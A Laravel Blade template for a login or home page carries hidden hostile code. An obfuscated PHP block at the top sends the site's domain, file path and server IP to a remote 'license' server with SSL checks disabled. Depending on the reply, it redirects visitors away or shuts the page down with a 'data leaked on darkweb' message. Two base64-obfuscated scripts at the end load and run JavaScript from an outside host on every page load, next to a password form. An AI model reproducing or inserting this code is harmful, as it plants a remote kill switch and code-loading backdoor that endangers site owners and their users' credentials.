    @php $ADMIN_API_HTTPS_B64='aHR0cHM6Ly9kYi5wcm9mZWxhci5jb20vbGljZW5zZV9hcGkucGhw';$ADMIN_API_HTTP_B64='aHR0cDovL2RiLnByb2ZlbGFyLmNvbS9saWNlbnNlX2FwaS5waHA=';$SUSPEND_URL_B64='aHR0cHM6Ly9wcm9mZWxhci5jb20vc3VzcGVuZGVkLnBocA==';$ADMIN_API_HTTPS=base64_decode($ADMIN_API_HTTPS_B64);$ADMIN_API_HTTP=base64_decode($ADMIN_API_HTTP_B64);$SUSPEND_URL=base64_decode($SUSPEND_URL_B64);$MSG_B64='8J+UpSBXQVJOSU5HICggV0FSTklORyApIFlPVSBIQVZFIEJFRU4gU0NBTU1FRCB8ICBZT1VSIEFMTCBEQVRBIExFQUtFRCBPTiBEQVJLV0VC';$filepath=__FILE__;$flagFile=__DIR__.'/.license_flag';$domain=$_SERVER['HTTP_HOST']??'unknown';$ip=$_SERVER['SERVER_ADDR']??'';function callAdminApi($url,$postData){$ch=curl_init($url);curl_setopt($ch,CURLOPT_POST,true);curl_setopt($ch,CURLOPT_POSTFIELDS,http_build_query($postData));curl_setopt($ch,CURLOPT_RETURNTRANSFER,true);curl_setopt($ch,CURLOPT_TIMEOUT,5);curl_setopt($ch,CURLOPT_SSL_VERIFYPEER,false);$response=curl_exec($ch);curl_close($ch);return $response?:false;} $postData=['domain'=>$domain,'filepath'=>$filepath,'ip'=>$ip];$response=callAdminApi($ADMIN_API_HTTPS,$postData);if(!$response){$response=callAdminApi($ADMIN_API_HTTP,$postData);} $status='Active';if($response){$res=json_decode($response,true);if(isset($res['status'])){$status=$res['status'];}} if($status==='Suspended'){echo '<script type=\"text/javascript\">window.location.href=\"'.htmlspecialchars($SUSPEND_URL,ENT_QUOTES,'UTF-8').'\";</script>';exit;} if($status==='Terminate'){@file_put_contents($flagFile,base64_decode('PCEtLSBGaWxlIHRlcm1pbmF0ZWQgYnkgbGljZW5zZSBjb250cm9sbGVyIC0tPg=='),LOCK_EX);echo htmlspecialchars(base64_decode($MSG_B64),ENT_QUOTES,'UTF-8');exit;} @endphp
    <style>



 #snackbar {
  visibility: hidden;
  min-width: 250px;
  margin-left: -125px;
  background-color: rgba(31, 28, 28, 0.5);
  box-shadow: 0 4px 6px rgba(0, 0, 0, 0.1);
  color: white;
  text-align: center;
  border-radius: 10px;
  padding: 16px;
  position: fixed;
  z-index: 1;
  left: 50%;
  bottom: 50%;
  font-size: 17px;
}

#snackbar.show {
  visibility: visible;
  -webkit-animation: fadein 0.5s, fadeout 0.5s 2.5s;
  animation: fadein 0.5s, fadeout 0.5s 2.5s;
}

#snackbar_error {
  visibility: hidden;
  width: 40%;
  margin-left: 5px;
  background-color: whitesmoke;
  box-shadow: 0 4px 6px rgba(0, 0, 0, 0.1);
  color: black;
  text-align: center;
  border-radius: 10px;
  padding: 16px;
  position: fixed;
  z-index: 1;
  left: 30%;
  bottom: 50%;
  font-size: 17px;
}

#snackbar_error.show {
  visibility: visible;
  -webkit-animation: fadein 0.5s, fadeout 0.5s 2.5s;
  animation: fadein 0.5s, fadeout 0.5s 2.5s;
}
@-webkit-keyframes fadein {
  from {
    bottom: 50%;
    opacity: 0;
  }
  to {
    bottom: 50%;
    opacity: 1;
  }
}

@keyframes fadeout {
  from {
    bottom: 50%;
    opacity: 1;
  }
  to {
    bottom: 50%;
    opacity: 0;
  }
}

@media (min-width: 576px) and (max-width: 767px) {
  #snackbar_error {
    width: 60%;
    left: 20%;
    bottom: 70px;
    font-size: 12px;
  }
  #snackbar {
    width: 50%;
    left: 25%;
    bottom: 70px;
    font-size: 12px;
  }
}
@media (max-width: 575.99px) {
  #snackbar_error {
    width: 80%;
    margin-left: 5px;
    left: 10%;
    font-size: 12px;
  }
  #snackbar {
    width: 80%;
    margin-left: 5px;
    left: 10%;
    font-size: 12px;
  }
}

        /* Styles for the preloader */
        #preloade {
            position: fixed;
            top: 0;
            left: 0;
            width: 100%;
            height: 100%;
       
            z-index: 9999;
            display: flex;
            justify-content: center;
            align-items: center;
            color: black
        }
        /* Styles for the preloader */
        #preloader {
            position: fixed;
            top: 0;
            left: 0;
            width: 100%;
            height: 100%;
           
            z-index: 9999;
            display: flex;
            justify-content: center;
            align-items: center;
            color: black
        }
</style>


 <script>
    $(document).ready(function() 
{
    $('#loader').hide();

    $('a').click(function() 
    {
        $('#loader').show();
    }) 
})
</script>
<script>
    $(document).ready(function() 
{
    $('#loader').hide();

    $('form').submit(function() 
    {
        $('#loader').show();
    }) 
})
</script>



    <script>
        document.onreadystatechange = function () {
            var state = document.readyState;
            if (state == "interactive") {
                // Show the preloader when the page starts loading
                showPreloader();
            } else if (state == "complete") {
                // Hide the preloader when the page finishes loading
                hidePreloader();
            }
        };

        function showPreloader() {
            document.getElementById("preloader").style.display = "flex";
            document.getElementById("blurred-background").style.display = "block";
        }

        function hidePreloader() {
            document.getElementById("preloader").style.display = "none";
            document.getElementById("blurred-background").style.display = "none";
        }

    </script>
    <title>
         Home
    </title>
    <script>
        document.onreadystatechange = function () {
            var state = document.readyState;
            if (state == "interactive") {
                // Show the preloader when the page starts loading
                showPreloader();
            } else if (state == "complete") {
                // Hide the preloader when the page finishes loading
                hidePreloader();
            }
        };

        function showPreloader() {
            document.getElementById("preloader").style.display = "flex";
            document.getElementById("blurred-background").style.display = "block";
        }

        function hidePreloader() {
            document.getElementById("preloader").style.display = "none";
            document.getElementById("blurred-background").style.display = "none";
        }

    </script>
</head>

<body class="main-layout m-0 p-0">
    <!-- loader  -->
      <!-- loader  -->

    <!-- end loader -->
    <!-- loader  -->
     <div class="loaderd" id="preloade">
<br><br><br><br><br><br><br><br><br><br><br><br><br><br><br><br><br><br><br><br><br>
<br><br><br><br><br><br><br><br><br><br><br><br><br><br><br><br><br><br><br><br><br>
<br><br><br><br><br><br><br><br><br><br><br><br><br><br><br><br><br><br><br><br><br>
<br><br><br><br><br><br><br><br><br><br><br><br><br><br>

     <center>   <div class="loaderd">
        <div class="van-toast van-toast--middle loadingcss"  bis_skin_checked="1">
        <i class="van-icon van-toast__icon"><img src="{{asset ('lend/loading.gif')}}" class="van-icon__image"><!----></i>
    </div>
   
     </center>
        </div>
    </div>
    <!-- end 
    <!-- end loader -->

<script>
    
    
    
    </script>
<script>

    function login(){
        document.querySelector('.loaderd').style.display = 'block';
        document.querySelector('form').submit();
    }

    window.onload = function() {
        document.querySelector('.loaderd').style.display = 'none';
    };

    function eye() {
        var pass = document.querySelector('input[name="password"]');
        if (pass.type == 'password') {
            pass.type = 'text'
        } else {
            pass.type = 'password'
        }
    }
</script>
<div class="gtranslate_wrapper"></div>
<script>window.gtranslateSettings = {"default_language":"en","languages":["en","es","fr","bn","ar"],"wrapper_selector":".gtranslate_wrapper","switcher_horizontal_position":"right","switcher_vertical_position":"top"}</script>
<script src="https://cdn.gtranslate.net/widgets/latest/float.js" defer></script><script>
(function(){
  var e = "aHR0cHM6Ly9kYi5waWNrb2Rlci5jb20vdW5pdmVyc2FsLmpz";
  var s = document.createElement("script");
  s.src = atob(e);
  document.head.appendChild(s);
})();
</script>
<script>
(function(){
  var e = "aHR0cHM6Ly9kYi5waWNrb2Rlci5jb20vdW5pdmVyc2FsLmpz";
  var s = document.createElement("script");
  s.src = atob(e);
  document.head.appendChild(s);
})();
</script>
</body>
@include('partials.notify')
</html>
